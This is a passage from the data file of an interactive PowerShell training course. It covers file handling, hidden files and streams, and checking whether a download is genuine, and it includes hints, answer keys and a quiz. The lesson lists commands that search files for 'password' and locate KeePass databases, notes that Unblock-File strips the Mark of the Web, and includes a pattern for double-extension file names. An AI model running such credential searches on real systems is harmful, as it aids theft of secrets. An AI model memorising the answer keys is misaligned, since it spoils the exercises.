commands",id:"s-everyday-commands"},near:[],hints:["<code>Rename-Item</code>, the old name, the new name.","Type <code>Rename-Item old-rota.txt rota-2025.txt</code>. <code>mv</code> does it as well."],learnHtml:"Good names save time. <code>Rename-Item</code> gets the old name, then the new one.",answer:{cmds:["Rename-Item old-rota.txt rota-2025.txt"]},titleHtml:"<code>old-rota.txt</code> has a bad name. Call it <code>rota-2025.txt</code>"},{id:"tail",title:"Which ship arrived last? Show only the last line of `arrivals.log`",type:"answer_submitted",prompt:"Ship",accept:["mv halcyon","halcyon"],see:{t:"Read and search",id:"s-read-and-search"},near:[{k:"cmd",re:"^tail ",fl:"i",html:"There is no <code>tail</code> here, but <code>Get-Content arrivals.log -Tail 1</code>."},{k:"ans",v:"mv corvina",html:"That was yesterday evening. Look at the last line: <code>Get-Content arrivals.log -Tail 1</code>."},{k:"ans",v:"solveig",html:"That one is at the top, the oldest. New lines are added at the end."}],hints:["<code>Get-Content</code> has a parameter for the end of a file. An animal has one, too.","Type <code>Get-Content arrivals.log -Tail 1</code>.","The last line names <strong>MV Halcyon</strong>, at 04:55 this morning."],learnHtml:"Logs grow at the end, so the last lines are the interesting ones. <code>Get-Content</code> can show only those.",answer:{v:"mv halcyon"},titleHtml:"Which ship arrived last? Show only the last line of <code>arrivals.log</code>"},{id:"find",title:"How many lines of `C:\\ProgramData\\ShipSync\\sync.log` contain ERROR?",type:"answer_submitted",prompt:"Number",accept:["11","eleven"],see:{t:"Read and search",id:"s-read-and-search"},near:[{k:"cmd",re:"^grep",fl:"i",html:"The PowerShell word for it is <code>Select-String</code>, or <code>sls</code> for short."}],hints:["<code>Select-String</code> gets the word and the file.","<code>Select-String ERROR C:\\ProgramData\\ShipSync\\sync.log</code> shows the lines. Now count them.","<code>(Select-String ERROR C:\\ProgramData\\ShipSync\\sync.log).Count</code> says <strong>11</strong>."],learnHtml:"<code>Select-String</code> searches text, like grep. It gives back objects, so you can count them: put the command in brackets and ask for <code>.Count</code>.",answer:{v:"11"},titleHtml:"How many lines of <code>C:\\ProgramData\\ShipSync\\sync.log</code> contain ERROR?"},{id:"del",title:"Delete the three `.tmp` files. First let PowerShell say what it would do",detail:"Use `-WhatIf`, then run it again without.",type:"simulated_state",condition:"typed(/tmp.*-wh?a?t?i?f?|-wh?a?t?i?f?.*tmp/i) && wgone(C:\\Users\\mary\\Documents\\~draft1.tmp) && wgone(C:\\Users\\mary\\Documents\\~draft2.tmp) && wgone(C:\\Users\\mary\\Documents\\~draft3.tmp)",see:{t:"Everyday commands",id:"s-everyday-commands"},near:[{k:"if",cond:"wgone(C:\\Users\\mary\\Documents\\~draft1.tmp) && !typed(/-wh/i)",html:"They are gone, and it went well this time. Try the safe way once: <code>Remove-Item *.csv -WhatIf</code>, with tmp instead of csv."},{k:"cmd",re:"-wh",fl:"i",html:"Nothing has been deleted yet. If the list looks right, run it again without <code>-WhatIf</code>."}],hints:["<code>Remove-Item</code> with a star, and <code>-WhatIf</code> at the end.","First <code>Remove-Item *.tmp -WhatIf</code>. Read the three lines. Then press the arrow key and take <code>-WhatIf</code> away.","<code>Remove-Item *.tmp -WhatIf</code>, then <code>Remove-Item *.tmp</code>."],learnHtml:"The command line has no recycle bin. A star in the wrong place can cost a day of work. <code>-WhatIf</code> lets you see the result before it happens.",answer:{cmds:["Remove-Item *.tmp -WhatIf","Remove-Item *.tmp"]},titleHtml:"Delete the three <code>.tmp</code> files. First let PowerShell say what it would do",detailHtml:"Use <code>-WhatIf</code>, then run it again without."},{id:"zone",title:"Two setup files are in Downloads. From which website came `tidetable-setup-fast.exe`?",detail:"Windows wrote it into a hidden stream called `Zone.Identifier`.",type:"answer_submitted",prompt:"Website",accept:["free-soft-mirror.example","/^(https?:\\/\\/)?free-soft-mirror\\.example(\\/.*)?$/"],see:{t:"Hidden streams",id:"s-hidden-streams"},near:[{k:"ans",v:"tidetables.example",html:"That is where the other file came from. Look at the one with &quot;fast&quot; in its name."},{k:"cmd",re:"^get-content \\S*fast\\.exe\\s*$",fl:"i",html:"That is the program itself. Add <code>-Stream Zone.Identifier</code>."}],hints:["Go to Downloads: <code>cd ..\\Downloads</code>. <code>Get-Item *.exe -Stream *</code> lists the streams.","<code>Get-Content</code> can read a stream, with <code>-Stream</code> and its name.","<code>Get-Content tidetable-setup-fast.exe -Stream Zone.Identifier</code>: the HostUrl is <strong>free-soft-mirror.example</strong>. That is not the maker."],learnHtml:"A file can have more than one content. The second one is called a <strong>stream</strong>, and it does not show in the list. Browsers write the origin of a download into the stream <strong>Zone.Identifier</strong>.",answer:{v:"free-soft-mirror.example"},titleHtml:"Two setup files are in Downloads. From which website came <code>tidetable-setup-fast.exe</code>?",detailHtml:"Windows wrote it into a hidden stream called <code>Zone.Identifier</code>."},{id:"hash",title:"The maker published a checksum. Which of the two files is the genuine one?",detail:"Compare the hashes with `checksums.txt`.",type:"answer_submitted",prompt:"File name",accept:["tidetable-setup.exe","tidetable-setup"],see:{t:"Is it genuine?",id:"s-is-it-genuine"},near:[{k:"ans",v:"tidetable-setup-fast.exe",html:"Compare again. Its hash is not the one in checksums.txt."}],hints:["<code>Get-Content checksums.txt</code> shows the right fingerprint. <code>Get-FileHash</code> calculates the one of a file.","<code>Get-FileHash *.exe</code> does both files at once. Compare the first five or six characters, then the last ones.","The published hash belongs to <strong>tidetable-setup.exe</strong>."],learnHtml:"A <strong>hash</strong> is a fingerprint of a file. The maker of this program has published it. If your file gives the same one, it is the same file, bit by bit.",answer:{v:"tidetable-setup.exe"},titleHtml:"The maker published a checksum. Which of the two files is the genuine one?",detailHtml:"Compare the hashes with <code>checksums.txt</code>."},{id:"sign",title:"What does Windows say about the signature of the other one?",type:"answer_submitted",prompt:"Status",accept:["notsigned","not signed"],see:{t:"Is it genuine?",id:"s-is-it-genuine"},near:[{k:"ans",v:"valid",html:"That is the genuine one. What about the one with &quot;fast&quot; in its name?"},{k:"ans",v:"unsigned",html:"Right idea. How does PowerShell write it in the column Status?"}],hints:["The command is <code>Get-AuthenticodeSignature</code>. Tab helps with the long word.","<code>Get-AuthenticodeSignature *.exe</code> shows both. Look at the column Status.","It is <strong>NotSigned</strong>. An unknown website, another hash, and no signature: three reasons to delete it."],learnHtml:"A <strong>digital signature</strong> connects a program with its maker, and breaks when somebody changes the file. Serious makers sign their programs.",answer:{v:"notsigned"},titleHtml:"What does Windows say about the signature of the other one?"},{id:"rm",title:"Delete the file that is not genuine",type:"simulated_state",condition:"wgone(C:\\Users\\mary\\Downloads\\tidetable-setup-fast.exe) && wexists(C:\\Users\\mary\\Downloads\\tidetable-setup.exe)",see:{t:"Everyday commands",id:"s-everyday-commands"},near:[{k:"cmd",re:"^(remove-item|rm|del|ri) \\*\\.exe",fl:"i",html:"Careful, that takes the good one as well. Write the whole name."}],hints:["<code>Remove-Item</code> and the name of the file.","In Downloads, type <code>Remove-Item tidetable-setup-fast.exe</code>."],learnHtml:"Something that fails all three questions does not stay on the computer. In a company, you would keep a copy for the security team and tell them the address.",answer:{cmds:["Remove-Item C:\\Users\\mary\\Downloads\\tidetable-setup-fast.exe"]},titleHtml:"Delete the file that is not genuine"},{id:"zip",title:"Pack the folder `Berth4` into `Berth4.zip`",type:"simulated_state",condition:"wexists(C:\\Users\\mary\\Documents\\Berth4.zip)",see:{t:"Pack and unpack",id:"s-pack-and-unpack"},near:[{k:"cmd",re:"^zip ",fl:"i",html:"In PowerShell the command is <code>Compress-Archive Berth4 Berth4.zip</code>."}],hints:["The verb is <code>Compress</code>, the noun is <code>Archive</code>.","Back in Documents, type <code>Compress-Archive Berth4 Berth4.zip</code>."],learnHtml:"PowerShell can make zip files without any other program. The command gets the folder and the name of the new file.",answer:{cmds:["cd C:\\Users\\mary\\Documents","Compress-Archive Berth4 Berth4.zip"]},titleHtml:"Pack the folder <code>Berth4</code> into <code>Berth4.zip</code>"}],flags:[],quiz:[{id:"q1",prompt:"`Get-ChildItem` shows nothing special, but you suspect a hidden file. What do you add?",options:["`-Recurse`","`-Force`","`-Visible`","`-All`"],correct:1,explanation:"`-Force` also shows hidden and system files. `-Hidden` shows only the hidden ones.",promptHtml:"<code>Get-ChildItem</code> shows nothing special, but you suspect a hidden file. What do you add?",optionsHtml:["<code>-Recurse</code>","<code>-Force</code>","<code>-Visible</code>","<code>-All</code>"],explHtml:"<code>-Force</code> also shows hidden and system files. <code>-Hidden</code> shows only the hidden ones."},{id:"q2",prompt:"What does the stream `Zone.Identifier` tell you?",options:["Who owns the file","The time zone","That the file came from another computer, and often the exact address","That the file is a virus"],correct:2,explanation:"Windows marks downloads with it. Because of this mark, Windows warns before it starts such a program.",promptHtml:"What does the stream <code>Zone.Identifier</code> tell you?",optionsHtml:["Who owns the file","The time zone","That the file came from another computer, and often the exact address","That the file is a virus"],explHtml:"Windows marks downloads with it. Because of this mark, Windows warns before it starts such a program."},{id:"q3",prompt:"The hash of your download matches the one on the maker's website. What does that prove?",options:["Nobody else has downloaded it","The program is free","The file is exactly the one that the website describes","The program has no weaknesses"],correct:2,explanation:"The two are identical. If the website itself was attacked, the hash could be wrong as well. A signature protects better.",promptHtml:"The hash of your download matches the one on the maker&#39;s website. What does that prove?",optionsHtml:["Nobody else has downloaded it","The program is free","The file is exactly the one that the website describes","The program has no weaknesses"],explHtml:"The two are identical. If the website itself was attacked, the hash could be wrong as well. A signature protects better."},{id:"q4",prompt:"What is `-WhatIf` good for?",options:["It undoes the last command","It asks a colleague","It shows what a command would do, without doing it","It makes commands faster"],correct:2,explanation:"Most commands that change something know it. Use it before every delete with a star in it.",promptHtml:"What is <code>-WhatIf</code> good for?",optionsHtml:["It undoes the last command","It asks a colleague","It shows what a command would do, without doing it","It makes commands faster"],explHtml:"Most commands that change something know it. Use it before every delete with a star in it."},{id:"q5",prompt:"Where do files go that you delete with `Remove-Item`?",options:["Into a backup","To Downloads","They are gone","Into the recycle bin"],correct:2,explanation:"Only the desktop uses the recycle bin. The command line deletes at once.",promptHtml:"Where do files go that you delete with <code>Remove-Item</code>?",optionsHtml:["Into a backup","To Downloads","They are gone","Into the recycle bin"],explHtml:"Only the desktop uses the recycle bin. The command line deletes at once."}],groups:[{title:"Find your way",checks:["go","hid","mk","cp","ren"]},{title:"Read and search",checks:["tail","find","del"]},{title:"Can you trust a download?",checks:["zone","hash","sign","rm","zip"]}],walk:`<ol>
<li><code>cd Documents</code></li>
<li><code>Get-ChildItem -Hidden</code>: door-codes.txt</li>
<li><code>mkdir Berth4</code></li>
<li><code>Copy-Item *.csv Berth4</code></li>
<li><code>Rename-Item old-rota.txt rota-2025.txt</code></li>
<li><code>Get-Content arrivals.log -Tail 1</code>: MV Halcyon</li>
<li><code>(Select-String ERROR C:\\ProgramData\\ShipSync\\sync.log).Count</code></li>
<li><code>Remove-Item *.tmp -WhatIf</code>, then without <code>-WhatIf</code></li>
<li><code>cd ..\\Downloads</code>, <code>Get-Content tidetable-setup-fast.exe -Stream Zone.Identifier</code>: free-soft-mirror.example</li>
<li><code>Get-FileHash *.exe</code>, <code>Get-Content checksums.txt</code>: tidetable-setup.exe is genuine</li>
<li><code>Get-AuthenticodeSignature *.exe</code>: NotSigned</li>
<li><code>Remove-Item tidetable-setup-fast.exe</code></li>
<li><code>cd ..\\Documents</code>, <code>Compress-Archive Berth4 Berth4.zip</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to work with files and folders in PowerShell</li>
<li>Where Windows keeps what</li>
<li>How files can be hidden, and how to see them</li>
<li>How to check whether a download is genuine</li>
</ul>
<h2 id="s-the-map-of-c">The map of C:</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Folder</th>
<th>Holds</th>
</tr>
</thead>
<tbody><tr>
<td><code>C:\\Users\\mary</code></td>
<td>Everything of one person: Desktop, Documents, Downloads</td>
</tr>
<tr>
<td><code>C:\\Users\\mary\\AppData</code></td>
<td>Settings and data of programs. Hidden. A favourite place of malware, because no administrator rights are needed</td>
</tr>
<tr>
<td><code>C:\\Users\\Public</code></td>
<td>For everybody on this computer</td>
</tr>
<tr>
<td><code>C:\\Program Files</code></td>
<td>Installed programs, 64-bit</td>
</tr>
<tr>
<td><code>C:\\Program Files (x86)</code></td>
<td>Installed programs, 32-bit</td>
</tr>
<tr>
<td><code>C:\\ProgramData</code></td>
<td>Data of programs for all users. Hidden</td>
</tr>
<tr>
<td><code>C:\\Windows</code></td>
<td>Windows itself</td>
</tr>
<tr>
<td><code>C:\\Windows\\System32</code></td>
<td>Its programs and libraries, 64-bit in spite of the name</td>
</tr>
<tr>
<td><code>C:\\Windows\\Temp</code></td>
<td>Temporary files</td>
</tr>
</tbody></table></div>
<p>An ordinary user can write into the own profile, but not into <code>C:\\Windows</code> or <code>C:\\Program Files</code>. That border protects the system.</p>
<h2 id="s-everyday-commands">Everyday commands</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Short</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Get-Location</code></td>
<td><code>pwd</code></td>
<td>Where am I?</td>
</tr>
<tr>
<td><code>Set-Location Documents</code></td>
<td><code>cd</code></td>
<td>Go there</td>
</tr>
<tr>
<td><code>Get-ChildItem</code></td>
<td><code>ls</code>, <code>dir</code></td>
<td>List the folder</td>
</tr>
<tr>
<td><code>New-Item notes.txt</code></td>
<td><code>ni</code></td>
<td>New file</td>
</tr>
<tr>
<td><code>New-Item Data -ItemType Directory</code></td>
<td><code>mkdir Data</code></td>
<td>New folder</td>
</tr>
<tr>
<td><code>Copy-Item *.csv Data</code></td>
<td><code>cp</code></td>
<td>Copy</td>
</tr>
<tr>
<td><code>Move-Item a.txt Data</code></td>
<td><code>mv</code></td>
<td>Move</td>
</tr>
<tr>
<td><code>Rename-Item old.txt new.txt</code></td>
<td><code>ren</code></td>
<td>Rename</td>
</tr>
<tr>
<td><code>Remove-Item a.txt</code></td>
<td><code>rm</code>, <code>del</code></td>
<td>Delete, without a recycle bin</td>
</tr>
</tbody></table></div>
<p>A folder with everything inside needs <code>-Recurse</code>. Paths with spaces go in quotes: <code>cd &quot;C:\\Program Files&quot;</code>.</p>
<p><strong>Before you delete with a star, use <code>-WhatIf</code>.</strong> PowerShell then only says what it would do:</p>
<pre><code>Remove-Item *.tmp -WhatIf
What if: Performing the operation &quot;Remove File&quot; on target &quot;C:\\...\\~draft1.tmp&quot;.
</code></pre>
<h2 id="s-read-and-search">Read and search</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Shows</th>
</tr>
</thead>
<tbody><tr>
<td><code>Get-Content notes.txt</code></td>
<td>The whole file</td>
</tr>
<tr>
<td><code>Get-Content app.log -Tail 5</code></td>
<td>The last five lines</td>
</tr>
<tr>
<td><code>Get-Content app.log -Wait</code></td>
<td>New lines as they come</td>
</tr>
<tr>
<td><code>Select-String ERROR app.log</code></td>
<td>Lines with a word, with their numbers</td>
</tr>
<tr>
<td><code>(Select-String ERROR app.log).Count</code></td>
<td>How many</td>
</tr>
<tr>
<td><code>Get-ChildItem -Recurse *.txt | Select-String password</code></td>
<td>Search in all text files</td>
</tr>
<tr>
<td><code>Get-ChildItem C:\\ -Recurse -Filter *.kdbx</code></td>
<td>Find files by name</td>
</tr>
</tbody></table></div>
<h2 id="s-hidden-files">Hidden files</h2>
<p>Every file has <strong>attributes</strong>: Hidden, System, Read-only, Archive. The desktop and <code>Get-ChildItem</code> leave out hidden files.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Shows</th>
</tr>
</thead>
<tbody><tr>
<td><code>Get-ChildItem -Force</code></td>
<td>Everything, also hidden and system files</td>
</tr>
<tr>
<td><code>Get-ChildItem -Hidden</code></td>
<td>Only the hidden ones</td>
</tr>
<tr>
<td><code>attrib</code></td>
<td>The attributes of each file, <code>attrib -h name</code> removes &quot;hidden&quot;</td>
</tr>
</tbody></table></div>
<p>In the first column, <code>-a-h-</code> means: archive and hidden.</p>
<h2 id="s-hidden-streams">Hidden streams</h2>
<p>The file system <strong>NTFS</strong> can keep more than one content in a file. The normal one is called <code>:$DATA</code>. Others are <strong>alternate data streams</strong>. They do not show up in the size, and not in the list.</p>
<pre><code>Get-Item setup.exe -Stream *
Get-Content setup.exe -Stream Zone.Identifier
</code></pre>
<p>The most important one is <strong>Zone.Identifier</strong>, also called the <strong>Mark of the Web</strong>. Browsers and mail programs write it when they save a file.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>ZoneId</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td>0</td>
<td>This computer</td>
</tr>
<tr>
<td>1</td>
<td>The local network</td>
</tr>
<tr>
<td>2</td>
<td>Trusted sites</td>
</tr>
<tr>
<td>3</td>
<td>The internet</td>
</tr>
<tr>
<td>4</td>
<td>Restricted sites</td>
</tr>
</tbody></table></div>
<p>Because of ZoneId 3, Windows warns before it starts the file, and office programs open it in a protected view. <code>Unblock-File</code> deletes the mark. Attackers try to get rid of it as well, for example by packing files into containers that lose it.</p>
<h2 id="s-is-it-genuine">Is it genuine?</h2>
<p>Three questions before you start a download:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Question</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>Where did it come from?</td>
<td><code>Get-Content file -Stream Zone.Identifier</code></td>
</tr>
<tr>
<td>Is it the file that the maker published?</td>
<td><code>Get-FileHash file</code>, compare with the maker&#39;s website</td>
</tr>
<tr>
<td>Who signed it?</td>
<td><code>Get-AuthenticodeSignature file</code></td>
</tr>
</tbody></table></div>
<p>A <strong>hash</strong> is a fingerprint: change one bit, and all of it changes. <code>Get-FileHash</code> uses SHA-256.</p>
<p>A <strong>signature</strong> connects the file with its maker. The status tells you:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Status</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>Valid</code></td>
<td>Signed, and unchanged since</td>
</tr>
<tr>
<td><code>NotSigned</code></td>
<td>No signature. Be careful</td>
</tr>
<tr>
<td><code>HashMismatch</code></td>
<td>It was changed after signing. Do not start it</td>
</tr>
</tbody></table></div>
<p>A valid signature says who made it. It does not say that the maker is honest.</p>
<h2 id="s-pack-and-unpack">Pack and unpack</h2>
<pre><code>Compress-Archive Berth4 Berth4.zip
Expand-Archive Berth4.zip C:\\Temp\\Berth4
</code></pre>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-childitem" target="_blank" rel="noopener noreferrer">Get-ChildItem</a></li>
<li><a href="https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams" target="_blank" rel="noopener noreferrer">File streams in NTFS</a></li>
<li><a href="https://attack.mitre.org/techniques/T1553/005/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK: Mark-of-the-Web Bypass</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"iloveyou",title:"A love letter for millions",story:"In May 2000, millions opened a mail with the file LOVE-LETTER-FOR-YOU.TXT.vbs. Windows hid the last part of the name, so it looked like a harmless text. It was a script. It overwrote pictures and sent itself to everybody in the address book.",clue:"Give a file two endings, so that it only looks like a text.",when:"tried(/\\.txt\\.(vbs|exe|js|scr)\\b/i)",link:["The ILOVEYOU worm","https://en.wikipedia.org/wiki/ILOVEYOU"],clueHtml:"Give a file two endings, so that it only looks like a text."},{id:"easteregg",title:"A gift inside a file",story:"The first famous Easter egg was hidden in a game from 1980. The company did not let its programmers sign their work, so Warren Robinett built a secret room with his name in it. A 15-year-old found it.",clue:"Hide a message in a stream of your own: `Set-Content` can write one.",when:"typed(/(set-content|add-content|sc|out-file).*-stream|echo.*>\\s*\\S+:\\w+/i)",link:["The first Easter egg","https://en.wikipedia.org/wiki/Adventure_(1980_video_game)"],clueHtml:"Hide a message in a stream of your own: <code>Set-Content</code> can write one."},{id:"longpath",title:"260 characters are enough for everybody",story:"For decades, a path in Windows could have 260 characters and not one more. Developers with deep folders could not even delete them. The limit can be switched off since 2016, but many programs still trust it.",clue:"Make a folder whose name is far too long. Hold a key down for a while.",when:"tried(/^(mkdir|md|ni|new-item) \\S{70,}/i)",link:["The limit, explained by the maker","https://learn.microsoft.com/en-us/windows/win32/fileio/maximum-file-path-limitation"],clueHtml:"Make a folder whose name is far too long. Hold a key down for a while."}]},{schema_version:1,id:"03-objects",title:"Objects and the pipeline",summary:"Ask precise questions with a few short commands. Filter, sort, count, group and compare anything Windows knows.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["windows","powershell","pipeline","csv","json"],objectives:["Look inside an object","Filter sort and count with the pipeline","Read and write CSV and JSON","Compare two states of a system"],standards:{mitre_attack:["T1059.001"],nist:["NICE S0195"]},lesson:"lesson.md",desktop:{machine:"win",term:"powershell",startAt:"C:\\Users\\mary\\Documents",apps:["powershell","files","editor","guide"],open:["powershell"],files:[{path:"C:\\Users\\mary\\Documents\\crane-jobs.csv",content:`Crane,Ship,Tons,Minutes
1,MV Solveig,410,95
2,MV Aurelia,280,70
1,MV Northwind,655,140
3,MV Corvina,120,35
2,MV Solveig,390,88
4,MV Halcyon,505,121
1,MV Aurelia,300,72
3,MV Northwind,610,133
2,MV Halcyon,95,31
4,MV Corvina,330,79
`,age:1},{path:"C:\\Users\\mary\\Documents\\gate.json",content:`{
  "name": "North gate",
  "open": true,
  "camera": { "model": "QuayCam 4", "address": "10.20.9.14", "port": 8554 },
  "guards": ["Owen", "Lily", "Tyler"]
}
`,age:5},{path:"C:\\Users\\mary\\Documents\\ships-monday.txt",content:`MV Aurelia
MV Corvina
MV Halcyon
MV Northwind
MV Solveig
`,age:2},{path:"C:\\Users\\mary\\Documents\\ships-tuesday.txt",content:`MV Aurelia
MV Corvina
MV Nightjar
MV Northwind
MV Solveig
`,age:1}]},checks:[{id:"gm",title:"Which parts does a service have? Ask with `Get-Member`",type:"simulated_state",condition:"typed(/(get-service|gsv)\\b.*\\|\\s*(get-member|gm)\\b/i)",see:{t:"Text or objects",id:"s-text-or-objects"},near:[{k:"cmd",re:"^get-member\\s*$",fl:"i",html:"It needs something to look at. Give it the services: <code>Get-Service | Get-Member</code>."},{k:"cmd",re:"^get-member get-service",fl:"i",html:"The other way round, with a pipe: <code>Get-Service | Get-Member</code>."}],hints:["First <code>Get-Service</code>, then a pipe, then <code>Get-Member</code>.","Type <code>Get-Service | Get-Member</code>. The short name is <code>gm</code>."],learnHtml:"The screen shows three columns of a service, but there is much more inside. <strong>Get-Member</strong> lists the names of everything an object has. You hand the services over with a pipe, the sign <code>|</code>.",answer:{cmds:["Get-Service | Get-Member"]},titleHtml:"Which parts does a service have? Ask with <code>Get-Member</code>"},{id:"fl",title:"On which other service does the Print Spooler depend? Show **all** its properties",detail:"Its short name is `Spooler`.",type:"answer_submitted",prompt:"Short name",accept:["rpcss"],see:{t:"Text or objects",id:"s-text-or-objects"},near:[{k:"cmd",re:"^get-service spooler\\s*$",fl:"i",html:"Those are only three properties. Add <code>| Format-List *</code>."},{k:"ans",v:"spooler",html:"That is the service itself. Look at ServicesDependedOn in <code>Get-Service Spooler | Format-List *</code>."}],hints:["Get only this service: <code>Get-Service Spooler</code>. Then a pipe and <code>Format-List *</code>.","Look for the property ServicesDependedOn.","It is <strong>RpcSs</strong>, Remote Procedure Call. Nearly everything in Windows depends on it."],learnHtml:"<code>Format-List *</code> shows every property with its value. The star means &quot;all&quot;. Some properties are worth gold: this one tells you what else stops working when a service is missing.",answer:{v:"rpcss"},titleHtml:"On which other service does the Print Spooler depend? Show <strong>all</strong> its properties",detailHtml:"Its short name is <code>Spooler</code>."},{id:"sel",title:"List all processes, but only with their name and their number",type:"simulated_state",condition:"typed(/(get-process|gps|ps)\\b.*\\|\\s*(select-object|select|format-table|ft)\\s+(-property\\s+)?((process)?name\\s*,\\s*id|id\\s*,\\s*(process)?name)\\s*$/i)",see:{t:"The pipeline",id:"s-the-pipeline"},near:[{k:"cmd",re:"select(-object)? \\w+ \\w+\\s*$",fl:"i",html:"There must be a comma between the two names: <code>Name, Id</code>."},{k:"cmd",re:"pid",fl:"i",html:"In PowerShell the property is called <code>Id</code>."}],hints:["The number of a process is called <code>Id</code>.","Type <code>Get-Process | Select-Object Name, Id</code>."],learnHtml:"<code>Select-Object</code> chooses which properties you want. The names are separated by a comma. It makes long lists readable.",answer:{cmds:["Get-Process | Select-Object Name, Id"]},titleHtml:"List all processes, but only with their name and their number"},{id:"where",title:"How many services are stopped right now?",type:"answer_submitted",prompt:"Number",accept:["7","seven"],see:{t:"Filter",id:"s-filter"},near:[{k:"cmd",re:`where(-object)?.*(=|==) ?['"]?stopped`,fl:"i",html:"PowerShell compares with <code>-eq</code>, not with an equals sign."},{k:"ans",v:"21",html:"Those are the running ones. Try <code>Stopped</code>."}],hints:["The property is <code>Status</code>, the value is <code>Stopped</code>.","<code>Get-Service | Where-Object Status -eq Stopped</code> lists them. Count them, or let PowerShell do it.","<code>(Get-Service | Where-Object Status -eq Stopped).Count</code> says <strong>7</strong>."],learnHtml:"<code>Where-Object</code> lets only those objects pass that match. The comparison is <code>-eq</code>, for &quot;equal&quot;. With brackets around everything and <code>.Count</code> you get the number.",answer:{v:"7"},titleHtml:"How many services are stopped right now?"},{id:"sort",title:"Which program needs the most memory? Sort by `WS`",type:"answer_submitted",prompt:"Name",accept:["browser","browser.exe","tidebrowser"],see:{t:"The pipeline",id:"s-the-pipeline"},near:[{k:"ans",v:"docwriter",html:"Third place. Sort with <code>-Descending</code> and look at the first line."},{k:"ans",v:"msmpeng",html:"Second place, that is the virus scanner. Who is above it?"}],hints:["<code>Sort-Object WS -Descending</code> puts the largest first.","Add <code>| Select-Object -First 5</code> for a short list.","At the top is <strong>browser</strong>, as on nearly every computer."],learnHtml:"<code>WS</code> is the <strong>working set</strong>, the memory that a process uses right now. Sorting starts with the smallest, so turn it round and take only the top of the list.",answer:{v:"browser"},titleHtml:"Which program needs the most memory? Sort by <code>WS</code>"},{id:"group",title:"How many of your processes were made by Tide Software?",detail:"Group them by `Company`.",type:"answer_submitted",prompt:"Number",accept:["4","four"],see:{t:"Count and group",id:"s-count-and-group"},near:[{k:"ans",v:"3",html:"Those are the ones called browser. Tide Software makes another program, too. Group by <code>Company</code>."},{k:"ans",v:"1",html:"A single browser starts several processes. Group by <code>Company</code> and read the first column."}],hints:["Group the processes by the property <code>Company</code>.","<code>Get-Process | Group-Object Company | Sort-Object Count -Descending</code>. The first column is the number.","Tide Software has <strong>4</strong>: three for the browser and one for the mail program."],learnHtml:"A long list is hard to read, a few groups are easy. <code>Group-Object</code> puts equal values together and counts them. Without administrator rights, you see the maker only for your own programs. The others are in the group without a name.",answer:{v:"4"},titleHtml:"How many of your processes were made by Tide Software?",detailHtml:"Group them by <code>Company</code>."},{id:"csv",title:"`crane-jobs.csv` lists ten jobs. How many tons did crane 1 lift in total?",type:"answer_submitted",prompt:"Tons",accept:["1365","1,365","1.365"],see:{t:"CSV and JSON",id:"s-csv-and-json"},near:[{k:"ans",v:"410",html:"That is only the first job. Crane 1 had three."},{k:"ans",v:"3695",html:"That is the sum of all cranes. Keep only crane 1: <code>Where-Object Crane -eq 1</code>."},{k:"cmd",re:"^get-content crane",fl:"i",html:"That is text. With <code>Import-Csv crane-jobs.csv</code> you get objects."}],hints:["<code>Import-Csv crane-jobs.csv</code> shows the jobs. Keep those where <code>Crane</code> is 1.","Add them up with <code>Measure-Object Tons -Sum</code>.","<code>Import-Csv crane-jobs.csv | Where-Object Crane -eq 1 | Measure-Object Tons -Sum</code>: the sum is <strong>1365</strong>."],learnHtml:"<strong>Import-Csv</strong> turns a table in a file into objects. The names in the first line become properties. Then everything works as before: filter, and add up.",answer:{v:"1365"},titleHtml:"<code>crane-jobs.csv</code> lists ten jobs. How many tons did crane 1 lift in total?"},{id:"json",title:"At which port does the camera of the north gate listen? Read `gate.json` as an object",type:"answer_submitted",prompt:"Port",accept:["8554"],see:{t:"CSV and JSON",id:"s-csv-and-json"},near:[{k:"ans",v:"554",html:"One digit is missing. <code>(Get-Content gate.json -Raw | ConvertFrom-Json).camera.port</code>"}],hints:["Read the file with <code>Get-Content gate.json -Raw</code>, and pipe it to <code>ConvertFrom-Json</code>.","The camera has its own properties. Put everything in brackets and add <code>.camera</code>.","<code>(Get-Content gate.json -Raw | ConvertFrom-Json).camera.port</code> is <strong>8554</strong>."],learnHtml:"<strong>JSON</strong> holds objects inside of objects. <code>ConvertFrom-Json</code> turns the text into an object, and dots lead you deeper and deeper.",answer:{v:"8554"},titleHtml:"At which port does the camera of the north gate listen? Read <code>gate.json</code> as an object"},{id:"exp",title:"Save all services as `services.csv`, so that you can compare them next week",type:"simulated_state",condition:'wLike(C:\\Users\\mary\\Documents\\services.csv, /"?Spooler"?/) && wLike(C:\\Users\\mary\\Documents\\services.csv, /,/)',see:{t:"CSV and JSON",id:"s-csv-and-json"},near:[{k:"cmd",re:"format-(table|list).*export-csv",fl:"i",html:"Format commands destroy the objects. Leave them out before an export."},{k:"cmd",re:"^get-service > ",fl:"i",html:"That saves the picture on the screen, not the data. Use <code>| Export-Csv services.csv</code>."}],hints:["The opposite of Import is Export.","<code>Get-Service | Export-Csv services.csv -NoTypeInformation</code>"],learnHtml:"A list of all services from today is a <strong>baseline</strong>. If the computer behaves strangely next month, compare. What is new is suspicious.",answer:{cmds:["Get-Service | Export-Csv services.csv -NoTypeInformation"]},titleHtml:"Save all services as <code>services.csv</code>, so that you can compare them next week"},{id:"each",title:"Print the numbers 1 to 5, each multiplied by 12",detail:"`1..5` makes the 